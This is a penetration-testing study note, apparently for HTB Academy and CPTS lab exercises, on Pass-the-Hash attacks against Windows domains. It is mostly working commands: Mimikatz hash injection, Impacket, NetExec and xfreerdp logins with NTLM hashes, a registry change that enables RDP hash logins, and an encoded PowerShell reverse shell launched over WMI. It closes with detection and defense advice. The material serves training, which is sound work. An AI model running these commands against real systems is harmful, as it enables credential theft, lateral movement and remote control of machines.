```markdown
---
tags:
  - cpts
  - penetration-testing
  - pass-the-hash
date: "2023-10-15"
status: complete
difficulty: advanced
---

# Pass the Hash (PtH) Attacks

> **🎯 Objective:** Understand and execute Pass the Hash attacks using various tools and techniques.

---

## 📋 Overview

**Pass the Hash (PtH)** is a lateral movement technique where an attacker uses a password hash instead of plain text for authentication. The NTLM protocol remains static until the password changes, making it vulnerable to PtH attacks.

### Key Concepts:
- **NTLM Authentication Protocol**
- **Windows SAM and NTDS.dit Databases**
- **Credential Dumping Tools (Mimikatz)**
- **Impacket Suite**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Enumerate network shares and services
nmap -sV --script smb-enum-shares.nse,ldap-search.nse <TARGET_IP>
```

### Service-Specific Enumeration
```bash
# Use crackmapexec to enumerate SMB shares
crackmapexec smb <TARGET_IP> -u administrator -H 30B3783CE2ABF1AF70F77D0660CF3453
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| NTLM Authentication Enabled | Allows PtH attacks | High |
| Weak Password Policies | Easier hash cracking | Medium |
| Unrestricted Administrative Access | Easy lateral movement | Critical |

### Misconfiguration Checklist
- [ ] NTLM authentication enabled on services
- [ ] No strong password policies in place
- [ ] Remote administrative access without proper restrictions

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Mimikatz PtH
```bash
# Example: Pass the Hash for user julio
mimikatz.exe privilege::debug "sekurlsa::pth /user:julio /rc4:64F12CDDAA88057E06A81B54E73B949B /domain:inlanefreight.htb /run:cmd.exe" exit
```

### Attack Vector 2: Invoke-TheHash PowerShell PtH
```powershell
# Import Invoke-TheHash module
Import-Module .\Invoke-TheHash.psd1

# Execute command via WMI
Invoke-WMIExec -Target DC01 -Domain inlanefreight.htb -Username julio -Hash 64F12CDDAA88057E06A81B54E73B949B -Command "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMAAA"
```

### Attack Vector 3: RDP PtH
```bash
# Connect using hash instead of password
xfreerdp /v:10.129.201.126 /u:julio /pth:64F12CDDAA88057E06A81B54E73B949B
```

---

## 🛡️ UAC and PtH Limitations

### Local Account Token Filter Policy
```cmd
# Enable RDP PtH
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
```

### Domain vs Local Account Differences
```bash
# Domain accounts (No UAC limitations)
✅ Full PtH capability against domain-joined machines

# Local accounts (UAC limitations)
⚠️ Limited to RID-500 Administrator by default
⚠️ Other local admins blocked unless policy changed
```

---

## 🎯 HTB Academy Lab Exercises

### Exercise 1: Basic PtH Access
**Objective**: Access target using Pass-the-Hash and read `C:\pth.txt`
```bash
# Method 1: Using Impacket
impacket-psexec administrator@TARGET_IP -hashes :30B3783CE2ABF1AF70F77D0660CF3453
type C:\pth.txt

# Method 2: Using NetExec
netexec smb TARGET_IP -u Administrator -H 30B3783CE2ABF1AF70F77D0660CF3453 -x "type C:\pth.txt"
```

### Exercise 2: RDP Registry Configuration
**Objective**: Identify and configure registry value for RDP PtH
```cmd
# Enable RDP PtH
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f

# Connect via RDP with hash
xfreerdp /v:TARGET_IP /u:Administrator /pth:30B3783CE2ABF1AF70F7D0660CF3453
```

### Exercise 3: Hash Extraction with Mimikatz
**Objective**: Extract David's NTLM hash from current session
```cmd
# Connect via RDP with Administrator
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords

# Look for David's account NTLM hash
```

### Exercise 4: Share Access with David's Hash
**Objective**: Use David's hash to access `\\DC01\david` share
```cmd
# Method 1: Using Mimikatz PtH
mimikatz.exe privilege::debug "sekurlsa::pth /user:david /rc4:DAVID_HASH /domain:inlanefreight.htb /run:cmd.exe" exit
net use \\DC01\david
type \\DC01\david\david.txt

# Method 2: From Linux using Impacket  
impacket-smbclient inlanefreight.htb/david@DC01 -hashes :DAVID_HASH
shares
use david
ls
get david.txt
```

### Exercise 5: Julio Share Access
**Objective**: Use Julio's hash to access `\\DC01\julio` share
```cmd
# Extract Julio's hash from Mimikatz output
mimikatz.exe privilege::debug "sekurlsa::pth /user:julio /rc4:64F12CDDAA88057E06A81B54E73B949B /domain:inlanefreight.htb /run:cmd.exe" exit
net use \\DC01\julio
type \\DC01\julio\julio.txt
```

### Exercise 6: Reverse Shell with Invoke-TheHash
**Objective**: Create reverse shell from DC01 to MS01 using Julio's hash
```powershell
# Step 1: Start Netcat listener on MS01
C:\tools\nc.exe -lvnp 8001

# Step 2: Import Invoke-TheHash module
Import-Module C:\tools\Invoke-TheHash.psd1

# Step 3: Execute reverse shell
Invoke-WMIExec -Target DC01 -Domain inlanefreight.htb -Username julio -Hash 64F12CDDAA88057E06A81B54E73B949B -Command "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMAAA"
```

---

## 📋 Pass the Hash Methodology

### Pre-Attack Requirements
```bash
# Hash acquisition methods
1. Local SAM database dumping
2. NTDS.dit extraction from Domain Controller
3. LSASS memory dumping
4. Network traffic interception
5. Credential dumping with Mimikatz/secretsdump
```

### Attack Decision Matrix
```bash
# Windows environment (internal access)
✅ Mimikatz sekurlsa::pth - Direct hash injection
✅ Invoke-TheHash - PowerShell framework

# Linux environment (remote access)
✅ Impacket suite - Multiple execution methods
✅ NetExec - Network-wide hash spraying
✅ Evil-WinRM - PowerShell remoting

# GUI access required
✅ xfreerdp with /pth - RDP with hash
```

### Execution Method Selection
```bash
# SMB execution (psexec, smbexec)
- Service creation and management
- Requires ADMIN$ share access
- Firewall-friendly (port 445)

# WMI execution (wmiexec)  
- Windows Management Instrumentation
- Requires DCOM permissions
- Stealthier than SMB methods

# PowerShell remoting (Evil-WinRM)
- Requires WinRM service enabled
- Remote Management Users membership
- Interactive PowerShell session

# RDP access (xfreerdp)
- Full GUI desktop access
- Requires Restricted Admin Mode
- Registry modification needed
```

---

## 🛡️ Detection and Defense

### Detection Indicators
```bash
# Network-based detection
- Multiple NTLM authentication attempts
- Unusual source IPs for administrative accounts
- Cross-subnet administrative activity
- Service creation/deletion patterns

# Host-based detection
- Abnormal process spawning patterns
- Registry modifications (DisableRestrictedAdmin)
- Unusual PowerShell execution
- Administrative tool usage from non-admin systems
```

### Defense Recommendations
```bash
# Authentication hardening
✅ Implement LAPS for local administrator passwords
✅ Disable NTLM where possible (use Kerberos)
✅ Enable Protected Process Light for LSASS
✅ Regular password rotation policies

# Network segmentation
✅ Limit administrative account network access
✅ Implement privileged access workstations (PAWs)
✅ Network access control (802.1X)
✅ Micro-segmentation for critical assets

# Monitoring and logging
✅ Monitor event ID 4624 (successful logons)
✅ Track service creation (event ID 7045)
✅ PowerShell script block logging
✅ Sysmon for detailed process monitoring
```

---

## 💡 Key Takeaways

1. **NTLM weakness** - Hash reuse without salt makes PtH possible.
2. **Multi-platform attacks** - Both Windows and Linux tools available.
3. **UAC limitations** - Local accounts restricted, domain accounts privileged.
4. **Registry dependencies** - RDP PtH requires DisableRestrictedAdmin modification.
5. **Protocol diversity** - SMB, WMI, WinRM, RDP all support hash authentication.
6. **Network impact** - Single hash can compromise multiple systems.
7. **Detection challenges** - Legitimate authentication protocols exploited.
8. **Defense strategy** - LAPS, Kerberos, and network segmentation critical.

---

*This comprehensive guide covers Pass the Hash attack techniques using Windows and Linux tools, based on HTB Academy's Password Attacks module.*
```